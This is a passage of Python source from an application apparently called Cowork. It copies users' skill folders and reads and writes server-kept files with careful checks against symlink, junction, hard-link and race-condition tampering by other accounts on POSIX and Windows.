            except PermissionError:
                copy.skip(path, SkillCopySkip.LINK_TARGET_NOT_THE_USERS, depth=depth, name=destination.name)
                return None
            except OSError as exc:
                if exc.errno not in (errno.ELOOP, errno.ENOTDIR, errno.ENAMETOOLONG):
                    raise
                copy.skip(path, SkillCopySkip.LINK_TO_NOTHING, depth=depth, name=destination.name)
                return None
            if expected is not None and not os.path.samestat(target_seen, expected):
                return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
            judged = _judged_by_where_it_leads(seen, target_seen, owner=owner, owners=copy.owners)
            if judged:
                verdict = _skill_link_leads_to(parent, name, seen=seen, target_seen=target_seen)
                if verdict is SkillCopySkip.CHANGED:
                    return SkippedSkillEntry(path, verdict)
                if verdict is not None:
                    copy.skip(link or path, verdict, depth=depth, name=destination.name)
                    return None
            target_name = os.readlink(name, dir_fd=parent.fd) if parent.fd is not None else os.readlink(path)
            if not os.path.samestat(seen, dir_lstat(parent, name)):
                return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
            target = parent.path / target_name
            # A link in a skill to a name the copy never copies, such as
            # deps -> node_modules or src -> .git, is left out by that name
            # too. At the top of skills/, the link's own name is the skill's,
            # so a skill kept in a hidden folder, such as team ->
            # ~/.team-skills, is copied.
            if depth > 0 and target.name not in ("", ".", "..") and _left_out_by_name(target.name):
                copy.skip(link or path, SkillCopySkip.EXCLUDED, depth=depth, name=destination.name)
                return None
            with ExitStack() as target_held:
                if os.name == "nt":
                    target_parent = _hold_windows_skills_folder(target_held, target.parent)
                    if target_parent is None:
                        return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
                else:
                    target_parent = target_held.enter_context(pinned_dir(target.parent))
                resolved = dir_stat(target_parent, target.name, follow_symlinks=True)
                if not target_seen.st_ino or not os.path.samestat(target_seen, resolved):
                    return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
                return _copy_skill_entry(
                    target_parent,
                    target.name,
                    destination,
                    copy=copy,
                    ancestors=ancestors | {link_id},
                    depth=depth,
                    in_a_library=in_a_library or judged,
                    link=link or path,
                    expected=target_seen,
                )
        if stat.S_ISREG(seen.st_mode):
            anton_reads_it = depth == 1 and destination.name in _SKILL_FILES_ANTON_READS
            if seen.st_size > SKILL_COPY_FILE_MAX_BYTES:
                copy.skip(link or path, SkillCopySkip.OVER_SIZE_CAP, depth=depth, name=destination.name)
                return None
            reserve = copy.take_metadata if anton_reads_it else copy.take
            if not reserve(seen.st_size):
                copy.skip(link or path, SkillCopySkip.OVER_TOTAL, depth=depth, name=destination.name)
                return None
            return _copy_skill_file(parent, name, destination, seen=seen, copy=copy, depth=depth)
        if not stat.S_ISDIR(seen.st_mode):
            copy.skip(link or path, SkillCopySkip.NOT_A_FILE_OR_FOLDER, depth=depth, name=destination.name)
            return None
        identity = (seen.st_dev, seen.st_ino)
        if not seen.st_ino:
            return SkippedSkillEntry(path, SkillCopySkip.UNREADABLE)
        if identity in ancestors:
            copy.skip(link or path, SkillCopySkip.LOOP, depth=depth, name=destination.name)
            return None
        parent_device = os.fstat(parent.fd).st_dev if parent.fd is not None else parent.path.stat().st_dev
        if seen.st_dev != parent_device:
            copy.skip(link or path, SkillCopySkip.OTHER_DEVICE, depth=depth, name=destination.name)
            return None
        with ExitStack() as held:
            child = _open_skills_folder(held, parent, path)
            if child is None:
                return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
            current = os.fstat(child.fd) if child.fd is not None else path.lstat()
            if not os.path.samestat(seen, current) or current.st_uid != seen.st_uid:
                return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
            try:
                marker = dir_lstat(child, _VIRTUAL_ENVIRONMENT_MARKER)
            except FileNotFoundError:
                marker = None
            if marker is not None:
                # Another account's marker is what a planted entry looks
                # like, so it drops the skill, as any other would. Root's
                # marker that others can write, or that the user can't read,
                # makes no virtual environment: the walk below leaves it out
                # alone, by its owner (_skill_entry_owner).
                marker_path = path / _VIRTUAL_ENVIRONMENT_MARKER
                marker_owner = _skill_entry_owner(marker_path, seen=marker, owners=copy.owners, in_a_library=True)
                if marker_owner is SkillCopySkip.ANOTHER_ACCOUNT:
                    return SkippedSkillEntry(marker_path, marker_owner)
                if marker_owner is None:
                    copy.skip(link or path, SkillCopySkip.VIRTUAL_ENVIRONMENT, depth=depth, name=destination.name)
                    return None
            reserve = copy.take_metadata if depth == 0 else copy.take
            if not reserve(0):
                copy.skip(link or path, SkillCopySkip.OVER_TOTAL, depth=depth, name=destination.name)
                return None
            destination.mkdir(mode=0o700)
            if depth == 0:
                copy.created_root = True
            below = ancestors | {identity}
            with dir_scandir(child) as entries:
                # Files first, each part in name order.
                names = [entry for _folder, entry in sorted((e.is_dir(follow_symlinks=False), e.name) for e in entries)]
            for entry in names:
                found = _copy_skill_entry(
                    child,
                    entry,
                    destination / entry,
                    copy=copy,
                    ancestors=below,
                    depth=depth + 1,
                    in_a_library=in_a_library and seen.st_uid != os.geteuid(),
                )
                if found:
                    return found
        return None
    except PrivateFolderRefused as refused:
        if refused.reason == "another_account":
            return SkippedSkillEntry(path, SkillCopySkip.ANOTHER_ACCOUNT)
        return SkippedSkillEntry(path, SkillCopySkip.UNREADABLE)
    except (OSError, *_windows_api_errors()):
        return SkippedSkillEntry(path, SkillCopySkip.UNREADABLE)


def _skill_entry_owner(
    path: Path, *, seen: os.stat_result, owners: _OwnersOnTheProjectsDisk, in_a_library: bool
) -> SkillCopySkip | None:
    """None when the entry at ``path``, which a stat found as ``seen``, is the user's to copy by its own owner; else why not.

    The owners are a private folder's: on POSIX this process's account, on
    Windows the user, Administrators or SYSTEM. On POSIX an entry root or an
    administrator owns (account_directory.is_administrator) is ROOT_OWNED,
    unless ``in_a_library``: it is the entry a link the copy judged led to
    (_skill_link_leads_to), such as a library an administrator installed
    under /opt, or it is in a folder of root's or an administrator's below
    that entry. Every folder on the way passed, and no other account can
    write those folders, so no other account could have put the entry
    there, and it counts when it has no group or other write bit and the
    user can read it, by its mode bits (_user_may_read) and by the kernel
    (``os.access``, which asks to search a folder too). There, one with
    such a write bit is ROOTS_WRITABLE, and one the user can't read is
    ROOTS_UNREADABLE. In the user's own folders, which a team may share,
    another account could give root's file a second name, so root's entries
    there stay ROOT_OWNED, whatever their mode, as a run with sudo can leave
    them. A link of theirs is always ROOT_OWNED,
    since its own mode means nothing: the caller judges it by where it leads.
    Any other owner is ANOTHER_ACCOUNT. On a disk that records no owner
    (``owners``), every entry is the user's. No probe file is made beside the
    entry.
    """
    if os.name == "nt":
        if _windows_file_is_the_users(path, link=False, probe=False) or not owners.recorded(seen.st_dev):
            return None
        return SkillCopySkip.ANOTHER_ACCOUNT
    if seen.st_uid == os.geteuid() or not owners.recorded(seen.st_dev):
        return None
    if not is_administrator(seen.st_uid):
        return SkillCopySkip.ANOTHER_ACCOUNT
    if not in_a_library or _is_link(seen):
        return SkillCopySkip.ROOT_OWNED
    if seen.st_mode & _SHARED_WRITE_BITS:
        return SkillCopySkip.ROOTS_WRITABLE
    wanted = os.R_OK | os.X_OK if stat.S_ISDIR(seen.st_mode) else os.R_OK
    if not _user_may_read(seen) or not os.access(path, wanted, follow_symlinks=False):
        return SkillCopySkip.ROOTS_UNREADABLE
    return None


def _judged_by_where_it_leads(
    seen: os.stat_result, target_seen: os.stat_result, *, owner: SkillCopySkip | None, owners: _OwnersOnTheProjectsDisk
) -> bool:
    """Whether a turn's copy judges the link whose lstat is ``seen`` by its resolution (_skill_link_leads_to), on POSIX.

    It does for a link root or an administrator made with one name
    (``owner`` is ROOT_OWNED), and for the user's own link that leads to an
    entry, ``target_seen``, that root or an administrator owns, such as a
    skills library an administrator installed under /opt. The user's own link
    to the user's own entry is followed as it is.
    """
    if os.name == "nt":
        return False
    if owner is SkillCopySkip.ROOT_OWNED:
        return seen.st_nlink == 1
    return (
        target_seen.st_uid != os.geteuid()
        and owners.recorded(target_seen.st_dev)
        and is_administrator(target_seen.st_uid)
    )


#: What a turn's copy leaves a link out as, by the verdict of its resolution
#: when that isn't KEPT (_skill_link_leads_to).
_SKILL_LINK_LEFT_OUT = {
    LinkVerdict.REFUSED: SkillCopySkip.LINK_TARGET_NOT_THE_USERS,
    LinkVerdict.WRITABLE: SkillCopySkip.LINK_TARGET_NOT_THE_USERS,
    LinkVerdict.UNREADABLE: SkillCopySkip.LINK_TARGET_NOT_THE_USERS,
    LinkVerdict.NOT_A_FILE_OR_FOLDER: SkillCopySkip.NOT_A_FILE_OR_FOLDER,
    LinkVerdict.TO_NOTHING: SkillCopySkip.LINK_TO_NOTHING,
}


def _skill_link_leads_to(
    folder: PinnedDir, name: str, *, seen: os.stat_result, target_seen: os.stat_result
) -> SkillCopySkip | None:
    """None when the link ``name`` in the open POSIX ``folder`` leads where a turn's copy may follow it; else why not.

    For a link the copy judges by where it leads (_judged_by_where_it_leads).
    ``seen`` is the link's lstat and ``target_seen`` the stat through it. The
    link is read through ``folder`` and resolved from the folder's real path
    (_resolve_link). It may be followed when it is KEPT and leads to the
    entry ``target_seen`` found: through no folder another account can
    write, to the user's own entry or to root's or an administrator's with
    no group or other write bit that the user can read. CHANGED when the
    folder, the link or what it leads to changed while it was judged.
    Otherwise the reason it is left out (_SKILL_LINK_LEFT_OUT): another
    account's entry, a folder on the way another account can write, and
    root's entry with a write bit or that the user can't read are
    LINK_TARGET_NOT_THE_USERS. Any other error, such as EIO, raises the
    OSError, which leaves the skill out as UNREADABLE.
    """
    here = Path(os.path.realpath(folder.path))
    if not os.path.samestat(os.stat(here), os.fstat(folder.fd)):
        return SkillCopySkip.CHANGED
    resolved = _resolve_link(here, os.readlink(name, dir_fd=folder.fd))
    if not os.path.samestat(dir_lstat(folder, name), seen):
        return SkillCopySkip.CHANGED
    if resolved.verdict is not LinkVerdict.KEPT:
        return _SKILL_LINK_LEFT_OUT[resolved.verdict]
    if resolved.seen is None or not os.path.samestat(resolved.seen, target_seen):
        return SkillCopySkip.CHANGED
    return None


def _copy_skill_file(
    parent: PinnedDir, name: str, destination: Path, *, seen: os.stat_result, copy: _SkillCopy, depth: int
) -> SkippedSkillEntry | None:
    """Read the checked file through its descriptor, preserving only owner access in the copy.

    Returns CHANGED when the file opened isn't the one lstat found, or it
    changed while it was read. At most the size lstat found is read, which
    the caller has checked against the copy's limits.
    """
    path = parent.path / name
    fd = dir_open(parent, name, os.O_RDONLY | O_NOFOLLOW | O_NONBLOCK)
    with os.fdopen(fd, "rb"):
        opened = os.fstat(fd)
        if (
            not seen.st_ino
            or not os.path.samestat(seen, opened)
            or opened.st_uid != seen.st_uid
            or opened.st_size != seen.st_size
        ):
            return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
        if os.name == "nt" and _volume_keeps_acls(path):
            import msvcrt

            owner = _handle_owner_sid(msvcrt.get_osfhandle(fd))
            if not owner_sid_is_accepted(owner, user_sid=_windows_user_sid(relative=name)) and copy.owners.recorded(
                opened.st_dev
            ):
                return SkippedSkillEntry(path, SkillCopySkip.ANOTHER_ACCOUNT)
        with destination.open("xb") as out:
            if depth == 0:
                copy.created_root = True
            for chunk in read_bounded(fd, seen.st_size):
                out.write(chunk)
        finished = os.fstat(fd)
        if (finished.st_ctime_ns, finished.st_mtime_ns) != (opened.st_ctime_ns, opened.st_mtime_ns):
            return SkippedSkillEntry(path, SkillCopySkip.CHANGED)
        if os.name != "nt":
            destination.chmod(0o600 | (opened.st_mode & stat.S_IXUSR))
    return None


def check_the_users_folder(top: Path) -> None:
    """Refuse the folder ``top`` while an entry at or below it isn't the user's own (first_entry_not_the_users).

    Raises PrivateFolderRefused naming the entry from ``~``.
    """
    found = first_entry_not_the_users(top)
    if found is not None:
        raise found.refusal()


def _home_entry_is_the_users(path: Path, *, seen: os.stat_result) -> bool:
    """Whether the entry at ``path``, which lstat found as ``seen``, has one of a private folder's owners, by its own owner alone."""
    if os.name == "nt":
        return _windows_file_is_the_users(path, link=False)
    return seen.st_uid == os.geteuid()


def read_the_users_file(path: Path) -> bytes | None:
    """The bytes of ``path`` when it is a regular file the user owns, read without following a link.

    None for anything else at the name, such as a file another account owns
    or a link, which the caller leaves unread. The owners are
    is_the_users_file's. Raises FileNotFoundError when the file or its folder
    is missing, and any other OSError the read gives.
    """
    with pinned_dir(path.parent) as folder:
        return read_the_users_entry(folder, path.name)


def read_the_users_entry(folder: PinnedDir, name: str) -> bytes | None:
    """read_the_users_file for the entry ``name`` in ``folder``, which the caller has pinned.

    For a caller that pins the folder itself, such as with the_users_folder.
    """
    with open_the_users_entry(folder, name) as stream:
        return None if stream is None else stream.read()


@contextmanager
def open_the_users_entry(folder: PinnedDir, name: str) -> Iterator[BinaryIO | None]:
    """Stream one checked regular file from a pinned folder, without following a link.

    None means the entry or the opened file failed its owner or identity
    check. Recovery can inspect the tail and replay the same open buffer.
    """
    if not is_child_name(name):
        raise ValueError("Read path must be a direct-child name")
    seen = dir_lstat(folder, name)
    if not _entry_is_the_users(folder, name, seen=seen, follow_links=False):
        yield None
        return
    fd = dir_open(folder, name, os.O_RDONLY | O_NOFOLLOW | O_NONBLOCK)
    fd = _kept_in_the_held_folder(folder, fd, made=False)
    with os.fdopen(fd, "rb") as stream:
        if not _opened_is_the_judged_file(fd, folder.path / name, judged=seen, strict=True):
            yield None
            return
        yield stream


def remove_old_users_entry(folder: PinnedDir, name: str, *, before: float) -> bool:
    """Remove only the user's old, regular file inside the checked folder."""
    if not is_child_name(name):
        raise ValueError("Removal path must be a direct-child name")
    if dir_lstat(folder, name).st_mtime >= before:
        return False
    with open_the_users_entry(folder, name) as stream:
        if stream is None:
            return False
        opened = os.fstat(stream.fileno())
        if opened.st_mtime >= before:
            return False
        if folder.fd is not None:
            if not os.path.samestat(opened, dir_lstat(folder, name)):
                return False
            dir_unlink(folder, name)
            return True
        # Windows descriptors share no delete. Capture the identity before
        # closing and request deletion through a verified handle afterwards.
        handle = _os_handle(stream.fileno())
        target, identity = _final_name(handle), _file_id(handle)
    return _remove_windows_entry_if_same(target, identity)


def _folder_is_a_link(path: Path) -> str:
    """The refusal for the folder at ``path``, which holds files the server keeps by fixed names, when it is a link."""
    return (
        f"{shown_from_home(path)} is a link, so Cowork won't read or write the files in it: another account may have "
        "put it there. Remove the link, and Cowork makes a folder of yours in its place."
    )


@contextmanager
def the_users_folder(
    path: Path, *, parent: PinnedDir | None = None, remove_if_empty: bool = False
) -> Iterator[PinnedDir]:
    """Pin the folder at ``path``, which holds files the server keeps by fixed names, for a read or write of one of them.

    For a folder the server makes for each conversation or Code task in the
    Cowork home, such as ``streams/<conversation id>`` or
    ``coding/sessions/<task id>``. An older build left the folder that holds
    them open to other accounts where the umask allowed it, so another
    account could have put a link to a folder of its own, or a folder of its
    own, at a name the server uses next. The checks of the files in it
    (read_the_users_entry, open_the_users_file_to_append) can't see that.

    So on the desktop (protect_desktop_project_dirs) the folder is opened
    without following a link, and must be a real folder the user owns, by
    its own owner, as a private folder is (_private_child): on POSIX this
    process's account, unless a probe file shows that the filesystem records
    no owner (_records_no_owner); on Windows the user, Administrators or
    SYSTEM (_windows_file_is_the_users), with the folder held open so no
    other open may rename or delete it while it is held, where Windows
    gives the hold the access that stops them (_windows_directory).
    Anything else raises PrivateFolderRefused, naming the folder from ``~``
    and saying what to do, with a warning that names it once, and nothing in
    it is read or written. A missing folder raises FileNotFoundError. On
    Windows each file made or opened in the folder is checked by its handle
    to be in the held folder before anything is written to it
    (_HeldWindowsFolder). The caller makes the folder with
    make_folder_following_no_link, so a link at its name, even one to
    nothing, reaches this check. Elsewhere, where the operator's files stay
    as they are, the folder is pinned as it is (pinned_dir).

    A desktop sweep supplies the already checked parent so a redirect of
    the parent cannot change where it reads or writes. With remove_if_empty
    it also tries to prune that same child at the end of the sweep.
    """
    from cowork.common.settings.app_settings import get_app_settings

    if parent is not None and (parent.path != path.parent or not is_child_name(path.name)):
        raise ValueError("Expected a direct child of the pinned folder")
    if remove_if_empty and parent is None:
        raise ValueError("Pruning requires a pinned parent")
    if not get_app_settings().protect_desktop_project_dirs:
        with pinned_dir(path) as folder:
            yield folder
        return
    if os.name == "nt":
        with _hold_the_users_windows_folder(path) as held:
            if parent is not None and (
                not isinstance(parent, _HeldWindowsFolder)
                or _final_name(held) != ntpath.join(_final_name(parent.held), path.name)
            ):
                raise _held_folder_refused(parent)
            yield _HeldWindowsFolder(None, path, held=held)
            if remove_if_empty:
                target, identity = _final_name(held), _file_id(held)
        if remove_if_empty:
            _remove_windows_entry_if_same(target, identity)
        return
    folder = _open_the_users_folder(path, parent=parent)
    try:
        yield folder
        if remove_if_empty and parent is not None:
            with suppress(OSError):
                if os.path.samestat(os.fstat(folder.fd), dir_lstat(parent, path.name)):
                    dir_rmdir(parent, path.name)
    finally:
        folder.close()


def _open_the_users_folder(path: Path, *, parent: PinnedDir | None = None) -> PinnedDir:
    """the_users_folder's POSIX half: the folder at ``path``, opened without following a link and checked."""
    with (pinned_dir(path.parent) if parent is None else nullcontext(parent)) as parent:
        try:
            folder = open_pinned_child(parent, path.name)
        except PermissionError as exc:
            raise _refused_folder(EntryNotTheUsers(path, unreadable=True).refusal(), path) from exc
        except OSError as exc:
            if exc.errno in (errno.ELOOP, errno.ENOTDIR) and _is_link(dir_lstat(parent, path.name)):
                raise _refused_folder(PrivateFolderRefused(_folder_is_a_link(path), reason="link"), path) from exc
            raise
    try:
        if os.fstat(folder.fd).st_uid != os.geteuid() and not _records_no_owner(folder):
            raise _refused_folder(EntryNotTheUsers(path, unreadable=False).refusal(), path)
    except BaseException:
        folder.close()
        raise
    return folder


@contextmanager
def _hold_the_users_windows_folder(path: Path) -> Iterator[object]:
    """the_users_folder's Windows half: hold the folder at ``path`` open, refusing a link or a folder that isn't the user's.

    Yields the handle that holds it (_windows_directory).
    """
    import pywintypes
    import winerror

    # A missing folder raises FileNotFoundError here, as on POSIX.
    os.lstat(path)
    with ExitStack() as held:
        try:
            hold = held.enter_context(_windows_directory(path, link_refusal=_folder_is_a_link(path)))
        except PrivateFolderRefused as refused:
            raise _refused_folder(refused, path) from None
        except pywintypes.error as exc:
            if exc.winerror in (winerror.ERROR_FILE_NOT_FOUND, winerror.ERROR_PATH_NOT_FOUND):
                raise FileNotFoundError(errno.ENOENT, os.strerror(errno.ENOENT), str(path)) from exc
            if exc.winerror == winerror.ERROR_ACCESS_DENIED:
                raise _refused_folder(EntryNotTheUsers(path, unreadable=True).refusal(), path) from exc
            raise
        if not _windows_file_is_the_users(path, link=False):
            raise _refused_folder(EntryNotTheUsers(path, unreadable=False).refusal(), path)
        yield hold.handle


def _refused_folder(refusal: PrivateFolderRefused, path: Path) -> PrivateFolderRefused:
    """``refusal``, for the folder at ``path``, once _warn_folder_refused has named it from ``~``."""
    _warn_folder_refused(shown_from_home(path), refusal.reason)
    return refusal


def make_folder_following_no_link(path: Path) -> None:
    """Make the folder at ``path``, for the_users_folder to check, without following a link at its name.

    Its parent is made as before. ``Path.mkdir(parents=True,
    exist_ok=True)`` follows a link at the name: a link to nothing then
    raises a bare FileExistsError, and a link into a folder the user can't
    search a bare PermissionError, so the turn or task fails without saying
    which folder it is. The last mkdir here leaves whatever holds the name as
    it is, so the_users_folder's own open, which follows no link, refuses a
    link there by name and warns once (folder_not_the_users).
    """
    path.parent.mkdir(parents=True, exist_ok=True)
    with suppress(FileExistsError):
        os.mkdir(path)


@dataclass(frozen=True)
class _HeldWindowsFolder(PinnedDir):
    """A folder the_users_folder holds open on Windows (_hold_the_users_windows_folder), used by its path.

    ``held`` is the handle that holds it. No other open may rename or delete
    the folder while it is held (_windows_directory), unless Windows refused
    the hold the access that stops them (_open_held_windows_directory). Its
    owner can still make an empty folder a junction in place once the checks
    have passed, and a file then made by the path lands in the folder the
    junction leads to. So each file made or opened in it is checked by its
    own handle, before anything is written to it, to be in the folder
    ``held`` holds (_kept_in_the_held_folder, _writer_in_the_held_folder).
    """

    held: object


class _OpenedElsewhere(NamedTuple):
    """A file that an open by path in a held Windows folder reached outside that folder (_outside_the_held_folder)."""

    # Windows' name for the file, by its handle, under the NT name of its
    # device, such as \Device\HarddiskVolume3\Users\x\turn_000000.jsonl.
    name: str
    # The file's volume serial number and file index, which tell it from
    # another file put at that name later.
    file_id: tuple[int, int, int]


def _outside_the_held_folder(folder: PinnedDir, fd: int) -> _OpenedElsewhere | None:
    """The file just opened as ``fd`` in ``folder``, when the_users_folder holds ``folder`` on Windows and the file is not in it; None otherwise.

    Windows names the file's folder and the held folder by their handles
    (GetFinalPathNameByHandle), so the answer is about the two files the
    handles reach, not about whatever holds their names now. A file that
    landed in the folder a junction leads to, or in another folder put at
    the held folder's name, has another folder, even when the junction or
    that folder has gone again by the time of the check. The caller has
    written nothing to the file yet. Any other folder passes: on POSIX the
    file was opened through the folder's own descriptor, and off the desktop
    the folder is used as it is.
    """
    if not isinstance(folder, _HeldWindowsFolder):
        return None
    handle = _os_handle(fd)
    name = _final_name(handle)
    if ntpath.dirname(name) == _final_name(folder.held):
        return None
    return _OpenedElsewhere(name=name, file_id=_file_id(handle))


def _held_folder_refused(folder: PinnedDir) -> PrivateFolderRefused:
    """The refusal for the held ``folder`` once a file opened in it reached another folder, with its warning."""
    return _refused_folder(PrivateFolderRefused(_folder_is_a_link(folder.path), reason="link"), folder.path)


def _kept_in_the_held_folder(folder: PinnedDir, fd: int, *, made: bool) -> int:
    """``fd``, just opened by path in ``folder``, once _outside_the_held_folder finds it in that folder.

    Otherwise ``fd`` is closed, the file is removed when this open ``made``
    it (_remove_the_file_opened_elsewhere), and PrivateFolderRefused names
    the folder. A file this open didn't make is left as it is.
    """
    try:
        elsewhere = _outside_the_held_folder(folder, fd)
    except BaseException:
        os.close(fd)
        raise
    if elsewhere is None:
        return fd
    os.close(fd)
    if made:
        _remove_the_file_opened_elsewhere(elsewhere)
    raise _held_folder_refused(folder)


@contextmanager
def _writer_in_the_held_folder(folder: PinnedDir, name: str, *, create_mode: int) -> Iterator[BinaryIO]:
    """dir_atomic_writer(folder, name), with its new file checked by _outside_the_held_folder before the caller writes to it.

    The new file is created with ``create_mode`` before the umask
    (new_file_mode). A new file outside the held folder raises
    PrivateFolderRefused naming the folder, and is removed
    (_remove_the_file_opened_elsewhere).
    """
    elsewhere: _OpenedElsewhere | None = None
    try:
        with dir_atomic_writer(folder, name, create_mode=create_mode) as stream:
            elsewhere = _outside_the_held_folder(folder, stream.fileno())
            if elsewhere is not None:
                raise _held_folder_refused(folder)
            yield stream
    finally:
        if elsewhere is not None:
            _remove_the_file_opened_elsewhere(elsewhere)


def _os_handle(fd: int) -> int:
    """The Windows handle under the descriptor ``fd``."""
    import msvcrt

    return msvcrt.get_osfhandle(fd)


def _final_name(handle) -> str:
    """Windows' name for the file or folder open as ``handle``, under the NT name of its device, as _held_on_a_share reads it."""
    import win32file

    return win32file.GetFinalPathNameByHandle(handle, _FILE_NAME_OPENED | _VOLUME_NAME_NT)


def _file_id(handle) -> tuple[int, int, int]:
    """The volume serial number and the file index of the Windows file open as ``handle``."""
    import win32file

    info = win32file.GetFileInformationByHandle(handle)
    return info[4], info[8], info[9]


#: SetFileInformationByHandle's class for FILE_DISPOSITION_INFO, which marks
#: an open file to be removed once its last handle closes.
_FILE_DISPOSITION_INFO = 4
#: The prefix that opens a file by the NT name of its device, as
#: GetFinalPathNameByHandle gives it with VOLUME_NAME_NT.
_NT_NAMESPACE = "\\\\?\\GLOBALROOT"


def _remove_the_file_opened_elsewhere(elsewhere: _OpenedElsewhere) -> None:
    """Remove the file an open in a held Windows folder made outside it, by a handle on that file alone.

    The caller has closed its own descriptor, which shares no delete. The
    file is opened again by its NT name, without following a link there,
    and removed through that handle only while it is still the file the
    open made (its volume serial number and file index), so nothing put at
    the name since is removed. A file that is gone, or that Windows won't
    open or remove, is left: the write is refused all the same.
    """
    _remove_windows_entry_if_same(elsewhere.name, elsewhere.file_id)


def _remove_windows_entry_if_same(name: str, identity: tuple[int, int, int]) -> bool:
    """Request deletion by handle only if the NT name still identifies the same entry."""
    import ctypes
    from ctypes import wintypes

    import ntsecuritycon
    import pywintypes
    import win32con
    import win32file

    class FileDispositionInfo(ctypes.Structure):
        """Windows' FILE_DISPOSITION_INFO: whether to remove the file when its last handle closes."""

        _fields_ = (("DeleteFile", wintypes.BOOLEAN),)

    try:
        handle = win32file.CreateFile(
            _NT_NAMESPACE + name,
            win32con.DELETE | ntsecuritycon.FILE_READ_ATTRIBUTES,
            _SHARE_ALL,
            None,
            win32con.OPEN_EXISTING,
            win32con.FILE_FLAG_BACKUP_SEMANTICS | win32file.FILE_FLAG_OPEN_REPARSE_POINT,
            None,
        )
    except pywintypes.error:
        return False
    try:
        if _file_id(handle) != identity:
            return False
        _set_file_information(handle, _FILE_DISPOSITION_INFO, FileDispositionInfo(DeleteFile=True))
        return True
    except (OSError, pywintypes.error):
        return False
    finally:
        handle.Close()


def new_file_mode() -> int:
    """The mode, before the umask, of a new file the server makes by a fixed name where it once wrote it plainly.

    0o600 on the desktop (protect_desktop_project_dirs), so the file is the
    user's alone from the start. Elsewhere 0o666, the mode a plain ``open()``
    or ``write_text`` gives before the umask, so a managed server's files
    keep the modes its umask gave them before.
    """
    from cowork.common.settings.app_settings import get_app_settings

    return 0o600 if get_app_settings().protect_desktop_project_dirs else 0o666


def write_in_the_users_folder(path: Path, content: bytes) -> None:
    """Put ``content`` at ``path``, a file the server keeps by its fixed name in a folder the_users_folder checks.

    For a Code task's session.json or events.jsonl. The bytes go to a new
    file under a unique name, which is renamed over the name
    (dir_atomic_writer), so a link or a second name at ``path`` is replaced,
    never written through. The new file takes new_file_mode's mode: 0600 on
    the desktop, and the umask's elsewhere. On the desktop the folder must be
    a real folder the user owns (the_users_folder), or PrivateFolderRefused
    names it and nothing is written. On Windows the new file is checked by
    its handle to be in the held folder before a byte goes into it
    (_writer_in_the_held_folder); a refusal there removes it.
    """
    with (
        the_users_folder(path.parent) as folder,
        _writer_in_the_held_folder(folder, path.name, create_mode=new_file_mode()) as stream,
    ):
        stream.write(content)


@functools.cache
def _warn_folder_refused(shown: str, reason: str) -> None:
    """Warn, once per folder and case, that the_users_folder refused the folder named ``shown`` from ``~``."""
    logger.warning(
        "Refused %s: it is a link, or a folder that isn't yours, so Cowork won't read or write the files "
        "in it. Remove it, or ask an administrator to",
        shown,
        extra={"event": "folder_not_the_users", "reason": reason},
    )


#: How open_the_users_file_to_append opens a file: to append, never through a
#: link, and never waiting on a FIFO at the name.
_APPEND = os.O_WRONLY | os.O_APPEND | O_NOFOLLOW | O_NONBLOCK

#: open_the_users_file_to_append's warning for each case it replaces a file in.
_REPLACED_BEFORE_APPENDING = {
    "not_the_users": (
        "Replaced %s with a new file of yours before writing to it: it was a link, not a regular "
        "file, or a file another account owns"
    ),
    "second_name": (
        "Gave %s a name of its own before writing to it: it had a second name, which another "
        "account may have made"
    ),
}


def open_the_users_file_to_append(
    path: Path, *, start_empty: bool = False, newline: str | None = None, folder: PinnedDir | None = None
) -> TextIO:
    """Open the file at ``path``, which the server writes by its fixed name, to append text to it.

    For a file in a folder the user had before the upgrade, such as a turn's
    stream buffer in the Cowork home or a Code task's events.jsonl. An older
    build left such folders open to other accounts where the umask allowed
    it, and the names are easy to guess. So nothing at the name is written
    through. The open never follows a link and never waits on a FIFO, and the
    entry must be a regular file. On the desktop (protect_desktop_project_dirs)
    it must also be the user's own (is_the_users_file's owners, judged
    without following a link) and have one name, or a second name only the
    user can have made (_is_own_hard_link). The folder that holds it, a
    conversation's or a Code task's, must there be a real folder the user
    owns too (the_users_folder), or PrivateFolderRefused names it and nothing
    is written.

    Anything else at the name is replaced: a new file, made under a unique
    name and renamed over the name (dir_atomic_writer), takes its place, with
    a warning that names it from ``~``. The new file holds the old one's bytes
    only when the old one is the user's own file with a second name and
    ``start_empty`` is off, so the append still reads the user's own file and
    renames the merged file over the name. Another account's bytes, or a link
    target's, are never read. A missing file is made by an exclusive create.
    A new file takes new_file_mode's mode: 0600 on the desktop, and the
    umask's elsewhere, as the plain open did before.

    With ``start_empty`` the file is cut to nothing first, for a writer that
    starts it afresh. Every write lands at the file's end. ``newline`` is
    open()'s, and the text is UTF-8.
    """
    from cowork.common.settings.app_settings import get_app_settings

    owners = get_app_settings().protect_desktop_project_dirs
    if folder is not None and (folder.path != path.parent or not is_child_name(path.name)):
        raise ValueError("Expected a direct child of the pinned folder")
    with (the_users_folder(path.parent) if folder is None else nullcontext(folder)) as held:
        fd = _open_to_append(held, path, owners=owners, start_empty=start_empty, create_mode=new_file_mode())
    return os.fdopen(fd, "a", encoding="utf-8", newline=newline)


def _open_to_append(folder: PinnedDir, path: Path, *, owners: bool, start_empty: bool, create_mode: int) -> int:
    """open_the_users_file_to_append's descriptor for ``path``, the entry ``path.name`` in ``folder``.

    A file it makes is created with ``create_mode`` before the umask.
    """
    name = path.name
    try:
        seen = dir_lstat(folder, name)
    except FileNotFoundError:
        try:
            fd = dir_open(folder, name, _APPEND | os.O_CREAT | os.O_EXCL, create_mode)
        except FileExistsError:
            seen = dir_lstat(folder, name)
        else:
            return _kept_in_the_held_folder(folder, fd, made=True)
    reason = _why_not_appended_to(folder, name, seen=seen, owners=owners)
    if reason is None:
        try:
            fd = dir_open(folder, name, _APPEND)
        except OSError as exc:
            # A link swapped in after the lstat.
            if exc.errno != errno.ELOOP:
                raise
            reason = "not_the_users"
        else:
            if folder.fd is None or os.path.samestat(os.fstat(fd), seen):
                fd = _kept_in_the_held_folder(folder, fd, made=False)
                if start_empty:
                    os.ftruncate(fd, 0)
                return fd
            os.close(fd)
            reason = "not_the_users"
    keep_bytes = reason == "second_name" and not start_empty
    with _writer_in_the_held_folder(folder, name, create_mode=create_mode) as stream:
        if keep_bytes:
            _copy_the_users_bytes(folder, name, seen=seen, into=stream)
        made = os.fstat(stream.fileno())
